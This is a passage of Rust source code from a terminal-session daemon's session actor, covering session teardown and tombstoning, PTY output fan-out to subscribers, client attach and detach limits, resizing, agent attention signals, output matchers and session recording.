        // this releases the writer thread and its pipe before recording and
        // persistent session state are finalized below.
        drop(stdin_tx);

        // Finalize any active recording FIRST, so the tombstone can carry the
        // finished `.cast` path and `session list` reports it briefly after
        // death. Recording is owned by the actor, so a session exiting is the
        // last thing that stops it (see the spec: stop on exit).
        if let Some(rec) = self.recorder.take() {
            let finished = tokio::task::spawn_blocking(move || rec.finish())
                .await
                .unwrap_or_else(|error| super::record::Finished {
                    path: self.record_last_path.clone().unwrap_or_default(),
                    capped: self.record_capped,
                    truncated: Some(format!("recording finalization task failed: {error}")),
                    dropped_bytes: self.record_dropped_bytes,
                    generation: self.record_generation,
                    late: false,
                });
            self.recording_completed(finished);
        }

        // A Stop (or a cap/failure folded by the loop) may already have
        // detached its finalization task. Close the actor's sender, then fold
        // any completion it has queued before building the tombstone.
        drop(self.recording_done_tx.take());
        let completion_drain = tokio::time::timeout(
            super::record::FINISH_TIMEOUT + std::time::Duration::from_millis(500),
            async {
                while let Some(finished) = recording_done_rx.recv().await {
                    self.recording_completed(finished);
                }
            },
        )
        .await;
        if completion_drain.is_err() {
            let reason = "recording completion still running at session shutdown timeout";
            let path = self
                .record_last_path
                .as_deref()
                .map(|path| path.display().to_string())
                .unwrap_or_default();
            tracing::warn!(
                target: "thegn::daemon",
                session = %self.meta.id,
                path = %path,
                reason = %reason,
                "recording could not be finalized — the .cast file is truncated"
            );
            self.record_truncated = Some(reason.to_string());
        }

        // Bury the corpse BEFORE anything observable. The ordering is the whole
        // fix for a real, reproduced bug: a `wait` woken by the exit event
        // re-queries the session table, and if the entry has already been
        // removed it gets `NotFound` and the run's exit code — and its entire
        // output — are lost. Inserting the tombstone first means the id is
        // never absent from *both* maps, so no observer can look between them
        // and see nothing. This is closed by construction, not by timing.
        #[cfg(test)]
        if let Some((reached, release)) = self.test_burial_gate.take() {
            let _ = reached.send(());
            let _ = release.await;
        }
        let entry = self.sessions.lock().await.get(&self.meta.id).map(|entry| {
            (
                Arc::clone(&entry.exit_result),
                entry.meta.worktree.clone(),
                entry.meta.cwd.clone(),
            )
        });
        if let Some((exit_result, worktree, cwd)) = entry {
            // A worktree rename during teardown updates the table, but its
            // message is never read: bury the session under its current path.
            if self.meta.worktree != worktree {
                let before = std::mem::replace(&mut self.meta.worktree, worktree);
                self.attention_prior_worktrees.extend(before);
            }
            self.meta.cwd = cwd;
            *exit_result
                .lock()
                .unwrap_or_else(std::sync::PoisonError::into_inner) = Some(exit_code);
        }
        let tomb = self.build_tombstone(exit_code);
        let final_screen = tomb.final_screen.clone();
        self.tombs
            .lock()
            .await
            .insert(self.meta.id.clone(), tomb, now_ms());

        // Publish the tombstone before closing the mailbox: a service caller
        // may already hold its sender, or be waiting for capacity, and that
        // send will fail when close() runs. Buffered snapshots reuse the same
        // final frame retained by the tombstone.
        self.drain_mailbox_after_exit(&mut msg_rx, &final_screen);

        // Any waiter still holding a matcher will never be satisfied now; drop
        // the senders so their `wait` resolves as exited rather than hanging
        // until its timeout.
        self.matchers.clear();

        // Terminal: tell subscribers (then close their channels by dropping),
        // tell the feed, and remove this session from the daemon's table.
        let exit = EventFrame::SessionExit {
            session: self.meta.id.clone(),
            code: exit_code,
        };
        self.deliver_exit_to_subscribers(&exit);
        let _ = self.events.send(Arc::new(exit)); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
        let _ = self.events.send(Arc::new(EventFrame::Sessions)); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
        self.sessions.lock().await.remove(&self.meta.id);

        // Only now close and drain the mailbox. A request queued while the
        // actor tore down (reaper, reader join and the recording drain can take
        // FINISH_TIMEOUT + 500ms) is answered or dropped here, and a dropped
        // `WatchOutput` reply makes its waiter read the tombstone for the exit
        // code — so the tombstone must already be buried and the live entry
        // gone, or the waiter reports `exited` with no code (THE-3427).
        self.drain_mailbox_after_exit(&mut msg_rx, &final_screen);
        // The session is gone entirely — no lease should outlive it.
        // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
        let _ = self.idle_tx.send(IdleTransition {
            session: self.meta.id.clone(),
            idle: false,
        });
        // A killed pane must not leave a permanently-raised hand: the session
        // that could answer it is gone (THE-68).
        self.clear_attention_row();
        // The session's agent-error state belongs to a corpse now: a
        // subscription-bridge consumer (or any direct reader) must not see
        // "this session is still raising" once the session is gone. Best
        // effort: the lock is short, and a stale entry costs only one
        // false-positive pass until the next session-list refresh drops it.
        super::agent_error_cache::clear(&self.meta.id);
        super::fork::cleanup_handoff(self.fork_handoff.as_deref());
        // The agent that read it is gone: drop (and so remove) its prompt file.
        drop(self.prompt_file.take());
        super::pty_diagnostics::record(
            &self.daemon_id,
            &self.meta.id,
            self.meta.pid,
            "teardown_complete",
            Some(if child_exited {
                "natural_exit_or_already_reaped"
            } else {
                "shutdown_terminated_and_reaped"
            }),
        );
        tracing::debug!(target: "thegn::daemon", session = %self.meta.id, code = ?exit_code, "session ended");
    }

    /// The process owner for `pid`, when it still names this session's child.
    /// Checked synchronously so the off-runtime signal never borrows the actor
    /// across an await (the actor is not `Sync`, and its `run` future must stay
    /// `Send`).
    fn owned_process(
        &self,
        session_id: &str,
        pid: u32,
    ) -> Result<crate::pane_pty::PtyProcessOwner, crate::pane_pty::PtyProcessRefusal> {
        if session_id != self.meta.id || self.meta.pid != Some(pid) {
            return Err(crate::pane_pty::PtyProcessRefusal::StaleIdentity);
        }
        Ok(self.pty.process.clone())
    }

    async fn on_suspend(
        process: Result<crate::pane_pty::PtyProcessOwner, crate::pane_pty::PtyProcessRefusal>,
        pid: u32,
    ) -> Result<(), crate::pane_pty::PtyProcessRefusal> {
        process?.suspend_off_runtime(pid).await
    }

    async fn on_resume(
        process: Result<crate::pane_pty::PtyProcessOwner, crate::pane_pty::PtyProcessRefusal>,
        pid: u32,
    ) -> Result<(), crate::pane_pty::PtyProcessRefusal> {
        process?.resume_off_runtime(pid).await
    }

    /// Send the terminal `SessionExit` frame to every subscriber.
    ///
    /// A subscriber whose channel is full (a lagged client still draining its
    /// backlog) cannot take the frame now, and dropping it would end that
    /// client's stream with no exit frame — indistinguishable from a lost
    /// connection. Such a subscriber gets the frame on a detached close path
    /// instead: a task that owns the sender, waits for room, and only then lets
    /// the channel close. Payload frames leave one channel slot free, so this
    /// path is only a defensive fallback for unexpected full-channel states.
    fn deliver_exit_to_subscribers(&mut self, exit: &EventFrame) {
        for sub in self.subs.drain(..) {
            match sub.tx.try_send(exit.clone()) {
                // Closed: the consumer went away; there is nobody to tell.
                Ok(()) | Err(mpsc::error::TrySendError::Closed(_)) => {}
                Err(mpsc::error::TrySendError::Full(frame)) => {
                    let session = self.meta.id.clone();
                    let client = sub.client_id;
                    let tx = sub.tx;
                    tokio::spawn(async move {
                        match tx.send(frame).await {
                            Ok(()) => {}
                            Err(_) => {
                                tracing::trace!(target: "thegn::daemon", session = %session, client = %client, "lagged subscriber left before the exit frame");
                            }
                        }
                    });
                }
            }
        }
    }

    /// Fold one PTY chunk into the authoritative state and fan it out.
    ///
    /// This is the single per-session byte funnel, so it is also where every
    /// supervision signal is derived: an `OSC 9`/`OSC 777` raised hand, the
    /// activity FSM's busy stamp, and any registered output matcher. All three
    /// are cheap and short-circuit on the common case (ordinary output, nobody
    /// waiting), because this function runs for every chunk the agent emits.
    fn on_output(&mut self, bytes: &[u8]) {
        #[cfg(test)]
        if let Some(turns) = self.test_output_turns.as_ref() {
            turns.fetch_add(1, Ordering::Relaxed);
        }
        // The scanner never consumes or rewrites, so the sequence still reaches
        // the emulator and the scrollback exactly as it arrived.
        self.osc.feed(bytes, &mut self.osc_signals);
        self.mode_parser.track_modes(bytes);
        if !self.osc_signals.is_empty() {
            // A chunk carrying several signals: the last one is what the agent
            // most recently asked for.
            let latest = self.osc_signals.drain(..).next_back();
            if let Some(sig) = latest {
                self.on_attention(sig);
            }
        }

        self.emulator.advance(bytes);
        let pushed_before = self.history.total_pushed();
        feed_bytes_to_history_at(
            bytes,
            &mut self.history,
            &mut self.history_partial,
            &mut self.history_stripper,
            crate::e2e_freeze::clock(),
        );
        self.seq += 1;

        // THE-89: classify the just-completed lines against the configured
        // harness-failure signature list in order. The final completed line
        // wins: a banner followed by normal output in one PTY read is already
        // resumed and must not leave the error bit raised.
        let pushed = self.history.total_pushed() - pushed_before;
        if self.has_agent && pushed > 0 && !self.error_signatures.is_empty() {
            classify_error_history(
                &mut self.error_state,
                &self.error_signatures,
                &self.history,
                pushed_before,
            );
            // Mirror the new state into the host-side cache. Cheap in-process
            // write; the cross-process path is a subscription bridge that
            // decodes the same state from the broadcast `Activity` frame.
            super::agent_error_cache::set(
                &self.meta.id,
                self.meta.worktree.clone(),
                self.error_state.error_active,
            );
            if let Ok(mut live) = self.live.lock() {
                live.error_active = self.error_state.error_active;
            }
            // Re-publish on a transition so the broadcast feed reflects the
            // new state (the `Activity` frame is the wire contract for both
            // the in-process reader and the host subscription bridge).
            self.publish_state();
        }

        // Tee to the recorder (the raw chunk, exactly as it arrived). Admission
        // is a nonblocking bounded enqueue; finalize once its worker is done.
        if let Some(rec) = self.recorder.as_mut() {
            rec.feed(bytes);
            if rec.done() {
                self.finalize_recording();
            }
        }

        // Output is the busy signal. Fold it now rather than waiting for the
        // tick, so a `Probe` between chunks sees `working` immediately.
        self.activity.note_output(unix_now_secs());
        // Wakes a subscribed panel topic for this worktree; one relaxed load
        // when none is.
        super::views::note_output(self.meta.worktree.as_deref(), self.meta.cwd.as_deref());
        record_last_output(&self.live, now_unix_secs_i64());
        self.observe_activity();
        self.check_matchers(self.history.total_pushed() - pushed_before);

        let session = self.meta.id.clone();
        let seq = self.seq;
        // Deliver to live subscribers. Lagged subscribers drop deltas until
        // their queue drains; recovery sends a snapshot that folds this chunk.
        let mut pruned = false;
        self.subs.retain_mut(|sub| {
            if sub.lagged {
                return true; // recovered subs resync below; still-lagged drop this delta
            }
            if sub.tx.capacity() <= EXIT_CHANNEL_RESERVE {
                sub.lagged = true;
                return true;
            }
            match sub.tx.try_send(EventFrame::PaneDelta {
                session: session.clone(),
                seq,
                bytes: bytes.to_vec(),
            }) {
                Ok(()) => true,
                Err(mpsc::error::TrySendError::Full(_)) => {
                    sub.lagged = true;
                    true
                }
                Err(mpsc::error::TrySendError::Closed(_)) => {
                    pruned = true;
                    false // client vanished without detach
                }
            }
        });
        if pruned {
            self.after_sub_change();
        }
        self.recover_lagged_subscribers();
    }

    /// Send a screen-only snapshot to lagged subscribers whose queues have
    /// drained below the recovery threshold. The actor is the sole sender, so
    /// capacity cannot decrease between the check and the nonblocking send.
    fn recover_lagged_subscribers(&mut self) {
        let mut recovered = Vec::new();
        let mut pruned = false;
        self.subs.retain_mut(|sub| {
            if !sub.lagged {
                return true;
            }
            if sub.tx.is_closed() {
                pruned = true;
                return false;
            }
            if sub.tx.capacity().saturating_sub(EXIT_CHANNEL_RESERVE) >= self.sub_cap.div_ceil(2) {
                sub.lagged = false;
                // The attachment id, not the client id: two principals may
                // hold subscriptions under the same client id, and only the
                // one that recovered is owed a resync.
                recovered.push(sub.attachment_id);
            }
            true
        });
        if pruned {
            self.after_sub_change();
        }
        if recovered.is_empty() {
            return;
        }

        // Resync is a repaint of an emulator that already holds the
        // scrollback — omit the history tail or it duplicates on every
        // lag recovery.
        let frame = self.snapshot_frame(false);
        for sub in self
            .subs
            .iter()
            .filter(|sub| recovered.contains(&sub.attachment_id))
        {
            if sub.tx.capacity() > EXIT_CHANNEL_RESERVE {
                let _ = sub.tx.try_send(frame.clone()); // best-effort: consumer may have gone away
            }
        }
        #[cfg(test)]
        self.record_fairness_turn("snapshot_resync");
    }

    #[cfg(test)]
    fn record_fairness_turn(&self, event: &'static str) {
        if let Some((turns, samples)) = self.test_fairness_observer.as_ref() {
            samples
                .lock()
                .unwrap_or_else(|poison| poison.into_inner())
                .push((event, turns.load(Ordering::Relaxed)));
        }
    }

    /// Check that `principal`'s attach as `client_id` may be admitted, before
    /// anything about the session changes. Dead subscribers are pruned first
    /// (a closed channel is only noticed on the next output chunk, which an
    /// idle session never produces).
    fn admit_attach(
        &mut self,
        principal: &str,
        client_id: &str,
        kind: AttachKind,
    ) -> Result<(), ControlError> {
        let before = self.subs.len();
        self.subs.retain(|s| !s.tx.is_closed());
        if self.subs.len() != before {
            self.after_sub_change();
        }
        let same_owner = |s: &Subscriber| s.principal == principal && s.client_id == client_id;
        // A reattach replaces the caller's own subscription of this id; an
        // observer may never displace an interactive one (it would silently
        // take the holder's seat and open a relay lease behind its back).
        if let Some(existing) = self.subs.iter().find(|s| same_owner(s))
            && kind == AttachKind::Observer
            && existing.kind == AttachKind::Interactive
        {
            return Err(ControlError::Conflict(format!(
                "client {client_id} already holds an interactive attach; an observer cannot replace it"
            )));
        }
        // What the new subscription adds on top of the one it replaces.
        let replaces = usize::from(self.subs.iter().any(same_owner));
        if principal != thegn_svc::control::LOCAL_PRINCIPAL
            && self.subs.len() - replaces >= MAX_SUBSCRIPTIONS_PER_SESSION
        {
            return Err(ControlError::ResourceExhausted(format!(
                "session {} already has {MAX_SUBSCRIPTIONS_PER_SESSION} attached clients",
                self.meta.id
            )));
        }
        if principal != thegn_svc::control::LOCAL_PRINCIPAL {
            let held = self
                .subs
                .iter()
                .filter(|s| s.principal == principal)
                .count();
            if held - replaces >= MAX_SUBSCRIPTIONS_PER_REMOTE_PRINCIPAL {
                return Err(ControlError::ResourceExhausted(format!(
                    "this pairing already holds {MAX_SUBSCRIPTIONS_PER_REMOTE_PRINCIPAL} attaches on session {}",
                    self.meta.id
                )));
            }
        }
        Ok(())
    }

    fn on_attach(
        &mut self,
        principal: String,
        client_id: String,
        kind: AttachKind,
        rows: u16,
        cols: u16,
        history: bool,
    ) -> Result<AttachReply, ControlError> {
        self.admit_attach(&principal, &client_id, kind)?;
        // A re-attach of a subscription this principal already holds is a
        // reconnect: it never changes the shared terminal's size (R8 O9).
        let reattach = self
            .subs
            .iter()
            .any(|s| s.principal == principal && s.client_id == client_id);
        // Last interactive writer wins the PTY size; observers never resize.
        // `0x0` is the wire's `resize=keep`: a client that reconnects after
        // its old subscription already lapsed asks for no size change.
        if kind == AttachKind::Interactive {
            if !reattach && rows > 0 && cols > 0 {
                self.on_resize(rows, cols);
            }
            // A reattach replays scrollback and a full-screen program
            // repaints: output we asked for, not agent work. And a human
            // attaching is the ack edge — the same one focusing a tab applies
            // in the compositor. An OBSERVER is a passive view: it must not
            // mark output solicited (that would suppress the activity and
            // attention signals of real agent work for any read token that
            // re-attaches in a loop) nor ack the session as read.
            self.activity.note_solicited(unix_now_secs());
            self.activity.mark_read();
            self.publish_state();
        }
        let snapshot = self.snapshot_frame(history);
        let (tx, rx) = mpsc::channel(self.sub_cap + EXIT_CHANNEL_RESERVE);
        // Replace a stale subscription from the same client (reconnect).
        let attachment_id = NEXT_ATTACHMENT_ID.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
        // The replaced one's channel closes, so its connection winds down, and
        // its later connection-owned detach no longer matches anything.
        self.subs
            .retain(|s| !(s.principal == principal && s.client_id == client_id));
        self.subs.push(Subscriber {
            principal,
            client_id,
            attachment_id,
            kind,
            tx,
            lagged: false,
        });
        self.after_sub_change();
        Ok(AttachReply {
            attachment_id,
            snapshot,
            frames: rx,
            // The connection-owned detach token is the attachment id itself.
            subscription: Some(attachment_id),
        })
    }

    fn on_detach(&mut self, principal: &str, client_id: &str, subscription: Option<u64>) {
        let before = self.subs.len();
        self.subs.retain(|s| {
            s.principal != principal
                || s.client_id != client_id
                || subscription.is_some_and(|token| token != s.attachment_id)
        });
        if self.subs.len() != before {
            self.after_sub_change();
        }
    }

    fn on_detach_attachment(&mut self, principal: &str, client_id: &str, attachment_id: u64) {
        let before = self.subs.len();
        self.subs.retain(|s| {
            s.principal != principal || s.client_id != client_id || s.attachment_id != attachment_id
        });
        if self.subs.len() != before {
            self.after_sub_change();
        }
    }

    /// Maintain the live listing row + signal interactive idle/busy
    /// transitions for the lease bookkeeping. The listing count includes
    /// observers, but the idle signal counts INTERACTIVE subscribers only (an
    /// `Observer` never holds the relay lease open), and only 0↔nonzero
    /// transitions are signaled — observer churn on a detached session must
    /// not refresh (re-open and extend) its relay grace.
    fn after_sub_change(&mut self) {
        let attached = self.subs.len() as u32;
        if let Ok(mut live) = self.live.lock() {
            live.attached = attached;
        }
        let interactive = self
            .subs
            .iter()
            .filter(|s| s.kind == AttachKind::Interactive)
            .count() as u32;
        if (interactive == 0) != (self.prev_interactive == 0) {
            // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
            let _ = self.idle_tx.send(IdleTransition {
                session: self.meta.id.clone(),
                idle: interactive == 0,
            });
        }
        self.prev_interactive = interactive;
        // The attached count is part of the roster row.
        let _ = self.events.send(Arc::new(EventFrame::Sessions)); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
    }

    fn on_resize(&mut self, rows: u16, cols: u16) {
        // Defensive clamp: the control API refuses oversized geometry, but an
        // in-process caller that bypasses it must never make the emulator
        // allocate past the bound (it allocates rows x cols cells). The actor
        // has no reply channel, so it clamps rather than refusing.
        let (cur_rows, cur_cols) = self.emulator.size();
        // Zero is "no size" on the control API (`check_pty_size`): a client
        // that cannot report its geometry (a proto3 attach with the field
        // unset) must keep the current axis, not shrink the child's winsize
        // and the authoritative grid to nothing.
        let rows = if rows == 0 { cur_rows } else { rows };
        let cols = if cols == 0 { cur_cols } else { cols };
        let (rows, cols) = (rows.min(MAX_PTY_ROWS), cols.min(MAX_PTY_COLS));
        if (cur_rows, cur_cols) == (rows, cols) {
            return; // no-op resize: don't SIGWINCH the child
        }
        if let Err(e) = self.pty.master.resize(portable_pty::PtySize {
            rows,
            cols,
            pixel_width: 0,
            pixel_height: 0,
        }) {
            tracing::warn!(target: "thegn::daemon", session = %self.meta.id, "pty resize failed: {e}");
        }
        self.emulator.resize(rows, cols);
        // Record the geometry change so the cast replays at the right size.
        if let Some(rec) = self.recorder.as_mut() {
            rec.resize(cols, rows);
        }
        // The SIGWINCH repaint that follows is solicited, not agent work.
        self.activity.note_solicited(unix_now_secs());
        if let Ok(mut live) = self.live.lock() {
            live.rows = rows;
            live.cols = cols;
        }
        // The geometry is part of the roster row; a no-op resize returned early.
        let _ = self.events.send(Arc::new(EventFrame::Sessions)); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
    }

    /// Serialize the authoritative screen as an ANSI repaint frame at the
    /// current `seq` (the warm-attach snapshot). `include_history` folds the
    /// scrollback tail in — wanted by a fresh client emulator, skipped on
    /// resyncs/reconnects whose emulator already holds it.
    fn snapshot_frame(&self, include_history: bool) -> EventFrame {
        let history_lines = if include_history {
            SNAPSHOT_HISTORY_LINES
        } else {
            0
        };
        self.snapshot_frame_with(history_lines)
    }

    /// `snapshot_frame` with an explicit scrollback budget — the
    /// tombstone keeps a smaller tail than a live warm attach.
    fn snapshot_frame_with(&self, history_lines: usize) -> EventFrame {
        let snap = snapshot_of(
            self.emulator.as_ref(),
            &self.history,
            history_lines,
            self.seq,
            self.mode_parser.modify_other_keys_level(),
        );
        EventFrame::PaneSnapshot {
            session: self.meta.id.clone(),
            seq: snap.seq,
            cols: snap.cols,
            rows: snap.rows,
            bytes: encode_ansi(&snap),
        }
    }

    // ── supervision ─────────────────────────────────────────────────────────

    /// Whether a real agent is bound to this session, in the FSM's three-valued
    /// vocabulary. A plain shell is a positive `Absent`, not `Unknown`: the
    /// daemon knows what it launched.
    fn agentness(&self) -> Agentness {
        if self.has_agent {
            Agentness::Present
        } else {
            Agentness::Absent
        }
    }

    /// This session's state in the four-word vocabulary a supervisor reasons
    /// about, via the same pure projection the sidebar uses.
    fn state(&self) -> PaneAgentState {
        let tier = if self.attention.is_some() {
            AttentionTier::Blocked
        } else {
            AttentionTier::Idle
        };
        pane_agent_state(self.activity.kind(), tier, self.has_agent)
    }

    /// Fold one observation and broadcast the result if it changed.
    fn observe_activity(&mut self) {
        let now = unix_now_secs();
        self.activity.observe(
            Observation {
                now,
                agent: self.agentness(),
                cpu_busy: false,
            },
            &self.cfg.activity,
        );
        self.publish_state();
    }

    /// When the activity observer next wants waking, as a tokio deadline.
    /// Recording completion is signalled separately by its worker.
    fn activity_deadline(&self) -> Option<tokio::time::Instant> {
        let now = tokio::time::Instant::now();
        self.activity
            .next_tick(&self.cfg.activity, unix_now_secs())
            .map(|secs| now + std::time::Duration::from_secs_f64(secs))
    }

    /// Broadcast a state transition. **Edge-triggered**: a working agent
    /// redrawing its spinner must not put a frame on the feed per chunk.
    fn publish_state(&mut self) {
        let state = self.state();
        if state == self.last_state
            && self.error_state.error_active == self.last_published_error_active
        {
            return;
        }
        self.last_state = state;
        if self.has_agent
            && let Ok(mut live) = self.live.lock()
        {
            live.agent_state = Some(state);
        }
        self.last_published_error_active = self.error_state.error_active;
        let ev = SessionActivityEvent {
            session: self.meta.id.clone(),
            worktree: self.meta.worktree.clone(),
            state: state_str(state).to_string(),
            activity: activity_str(self.activity.kind()).to_string(),
            since_ms: self
                .activity
                .state_since()
                .map(|s| (s * 1000.0) as i64)
                .unwrap_or_else(now_ms),
            seq: self.seq,
            message: self.attention.as_ref().map(|a| a.body.clone()),
            // THE-89: the harness-failure banner flag, tracked separately
            // from the activity FSM's four-word state.
            error_active: self.error_state.error_active,
        };
        match serde_json::to_string(&ev) {
            // best-effort: a feed with no subscribers is the normal case.
            Ok(json) => {
                let _ = self.events.send(Arc::new(EventFrame::Activity { json })); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
            }
            Err(e) => {
                tracing::warn!(target: "thegn::daemon", session = %self.meta.id, "activity event encode failed: {e}");
            }
        }
    }

    /// A process raised its hand.
    fn on_attention(&mut self, sig: AttentionSignal) {
        tracing::debug!(
            target: "thegn::daemon",
            session = %self.meta.id,
            body = %sig.body,
            "attention signal",
        );
        // A raised hand supersedes a harness banner. Keep the live attention
        // reason singular: once the session is blocked, the user should see
        // the input request rather than a stale failure bit (THE-89).
        self.clear_error_state();
        let message = match &sig.title {
            Some(t) if !t.is_empty() => format!("{t} — {}", sig.body),
            _ => sig.body.clone(),
        };
        let title = sig.title.clone().unwrap_or_default();
        let body = sig.body.clone();
        self.attention = Some(sig);
        self.publish_state();

        // A raised hand is LIVE STATE, not an inbox event: upsert it in
        // `session_attention` (one row per session, deleted the moment the user
        // answers) instead of appending an `agent_attention` notification per
        // agent turn. Claude Code and friends emit one at the end of EVERY
        // turn, so the old write filled the inbox with rows that no "clear all"
        // could retire and that kept the worktree Blocked after it was answered
        // (THE-68). The sidebar still lights up — `attention_status` reads this
        // table into the same `AgentNeedsInput` evidence.
        //
        // A session with no worktree writes nothing: an unattributed hand can
        // light no sidebar row. The live feed state is unchanged either way.
        let Some(worktree) = self.meta.worktree.clone().filter(|w| !w.is_empty()) else {
            return;
        };
        let db = self.db.clone();
        // Claimed on the actor loop, checked under the DB lock: see
        // [`Self::attention_gen`].
        let gen_at_raise = self
            .attention_gen
            .fetch_add(1, std::sync::atomic::Ordering::SeqCst)
            + 1;
        // Raise-only stamp for the opt-in audit write: see
        // [`Self::attention_raise_seq`].
        let raise_seq = self
            .attention_raise_seq
            .fetch_add(1, std::sync::atomic::Ordering::SeqCst)
            + 1;
        let write = AttentionWrite {
            session: self.meta.id.clone(),
            worktree,
            title,
            body,
            message,
            inbox_row: self.cfg.notifications.agent_attention_inbox,
            gen_at_raise,
            raise_seq,
        };
        let attention_gen = self.attention_gen.clone();
        let attention_raise_seq = self.attention_raise_seq.clone();
        tokio::task::spawn_blocking(move || {
            let db = db.lock().expect("daemon db lock");
            persist_attention(&db, &write, &attention_gen, &attention_raise_seq);
        });
    }

    /// Lower this session's raised hand in the shared `session_attention`
    /// table. Off-thread for the same reason the write is: the byte funnel and
    /// the actor loop must never block on SQLite.
    fn clear_attention_row(&mut self) {
        // Claim a generation on the actor loop BEFORE the delete is queued, so a
        // raise still waiting for a blocking slot sees the counter has moved and
        // declines to write. See [`Self::attention_gen`].
        self.attention_gen
            .fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        let db = self.db.clone();
        let session = self.meta.id.clone();
        let mut worktrees = std::mem::take(&mut self.attention_prior_worktrees);
        worktrees.push(self.meta.worktree.clone().unwrap_or_default());
        tokio::task::spawn_blocking(move || {
            use thegn_core::store::NotificationStore;
            let db = db.lock().expect("daemon db lock");
            if let Err(e) = db.clear_session_attention(&session) {
                tracing::warn!(target: "thegn::daemon", "attention state clear failed: {e}");
            }
            for worktree in &worktrees {
                if let Err(e) =
                    db.mark_notification_read_by_source("agent_attention", &session, worktree)
                {
                    tracing::warn!(target: "thegn::daemon", "attention notification resolve failed: {e}");
                }
            }
        });
    }

    /// The worktree directory moved: follow it in the actor's own identity and
    /// in the state it published under the old path.
    fn on_rekey_worktree(&mut self, rekey: &WorktreeRekey) {
        let before = self.meta.worktree.clone();
        rekey.apply(&mut self.meta.worktree, &mut self.meta.cwd);
        if self.meta.worktree == before {
            return;
        }
        if self.error_state.error_active {
            super::agent_error_cache::set(&self.meta.id, self.meta.worktree.clone(), true);
        }
        let Some(sig) = &self.attention else {
            return;
        };
        // Re-file the raised hand. Claiming a generation makes a raise still
        // queued with the old path decline its write, and a later answer makes
        // this one decline: see [`Self::attention_gen`].
        self.attention_prior_worktrees.extend(before);
        let generation = self
            .attention_gen
            .fetch_add(1, std::sync::atomic::Ordering::SeqCst)
            + 1;
        let mut row = thegn_core::osc_attention::SessionAttention {
            session: self.meta.id.clone(),
            worktree_path: self.meta.worktree.clone().unwrap_or_default(),
            title: sig.title.clone().unwrap_or_default(),
            body: sig.body.clone(),
            since: thegn_core::util::now(),
        };
        let db = self.db.clone();
        let attention_gen = self.attention_gen.clone();
        tokio::task::spawn_blocking(move || {
            use thegn_core::store::NotificationStore;
            let db = db.lock().expect("daemon db lock");
            if attention_gen.load(std::sync::atomic::Ordering::SeqCst) != generation {
                return;
            }
            // Keep how long the hand has been up.
            if let Some(filed) = db
                .list_session_attention()
                .unwrap_or_default()
                .into_iter()
                .find(|filed| filed.session == row.session)
            {
                row.since = filed.since;
            }
            if let Err(e) = db.put_session_attention(&row) {
                tracing::warn!(target: "thegn::daemon", "attention state re-file failed: {e}");
            }
        });
    }

    /// Input reached the child: suppress the echo that follows, and treat it as
    /// the user answering a raised hand.
    fn on_input(&mut self) {
        self.activity.note_input(unix_now_secs());
        let had_attention = self.attention.take().is_some();
        let had_error = self.clear_error_state();
        if had_attention || had_error {
            self.publish_state();
        }
        if had_attention {
            // The user answered — lower the hand in the shared table too, or
            // the worktree stays Blocked forever (the old notification row did
            // exactly that, against this capability's own spec).
            self.clear_attention_row();
        }
    }

    /// Clear the transient harness-error bit and mirror the transition to the
    /// host-side cache. Returns whether a live error was actually cleared so
    /// callers can publish an otherwise activity-neutral state transition.
    fn clear_error_state(&mut self) -> bool {
        if !self.error_state.error_active {
            return false;
        }
        self.error_state.clear_on_resume();
        super::agent_error_cache::set(
            &self.meta.id,
            self.meta.worktree.clone(),
            self.error_state.error_active,
        );
        if let Ok(mut live) = self.live.lock() {
            live.error_active = self.error_state.error_active;
        }
        true
    }

    /// Register an output matcher, firing at once if the pattern is already in
    /// the retained scrollback.
    fn on_watch(&mut self, re: regex::Regex, reply: oneshot::Sender<u64>) {
        // The whole retained ring, not a snapshot-sized tail: the contract is
        // "retained scrollback" and the regex engine is linear-time, so a line
        // still in the ring must match however far back it scrolled.
        let hit = (0..self.history.len())
            .filter_map(|i| self.history.get(i))
            .any(|line| re.is_match(line));
        if hit {
            // best-effort: the waiter may already have timed out.
            let _ = reply.send(self.seq);
            return;
        }
        // `check_matchers` prunes abandoned waiters only when output arrives;
        // a script polling `wait --until match:` with a short timeout against
        // a quiet session would otherwise grow this list without bound.
        self.matchers.retain(|(_, reply)| !reply.is_closed());
        self.matchers.push((re, reply));
    }

    /// Test the lines this chunk completed against every live matcher, and drop
    /// matchers whose waiter has gone away.
    fn check_matchers(&mut self, pushed: u64) {
        if self.matchers.is_empty() {
            return;
        }
        let fresh: Vec<String> = if pushed == 0 {
            Vec::new()
        } else {
            let len = self.history.len();
            let start = len.saturating_sub(pushed as usize);
            (start..len)
                .filter_map(|i| self.history.get(i))
                .map(str::to_string)
                .collect()
        };
        let seq = self.seq;
        let mut kept = Vec::with_capacity(self.matchers.len());
        for (re, reply) in std::mem::take(&mut self.matchers) {
            if reply.is_closed() {
                continue; // the waiter timed out — this is the leak guard
            }
            if fresh.iter().any(|line| re.is_match(line)) {
                let _ = reply.send(seq); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
            } else {
                kept.push((re, reply));
            }
        }
        self.matchers = kept;
    }

    /// Handle a `sessions.record` request (start/stop/status). Owned by the
    /// actor so recording is unaffected by client attach/detach.
    fn on_record(&mut self, spec: RecordSpec) -> Result<RecordStatus, ControlError> {
        self.finalize_done_recording();
        match spec {
            RecordSpec::Start => {
                if self.recorder.is_some() {
                    return Ok(self.record_status()); // already recording — idempotent
                }
                let (rows, cols) = self.emulator.size();
                match super::record::Recorder::start(&self.meta.id, cols, rows, &self.cfg) {
                    Ok(rec) => {
                        let path = rec.path().to_string_lossy().into_owned();
                        if let Ok(mut live) = self.live.lock() {
                            live.recording = Some(path);
                        }
                        self.record_last_path = Some(rec.path().to_path_buf());
                        self.record_capped = false;
                        self.record_truncated = None;
                        self.record_dropped_bytes = 0;
                        self.record_generation = rec.generation();
                        self.record_stopping = false;
                        self.recorder = Some(rec);
                        // Refresh listings + any attached UI recording chip.
                        let _ = self.events.send(Arc::new(EventFrame::Sessions)); // best-effort: send: the consumer may be gone; a closed channel is the consumer going away
                        Ok(self.record_status())
                    }
                    Err(error) => Err(super::record::start_error_to_control(error)),
                }
            }
            RecordSpec::Stop => {
                self.finalize_recording();
                Ok(self.record_status())
            }
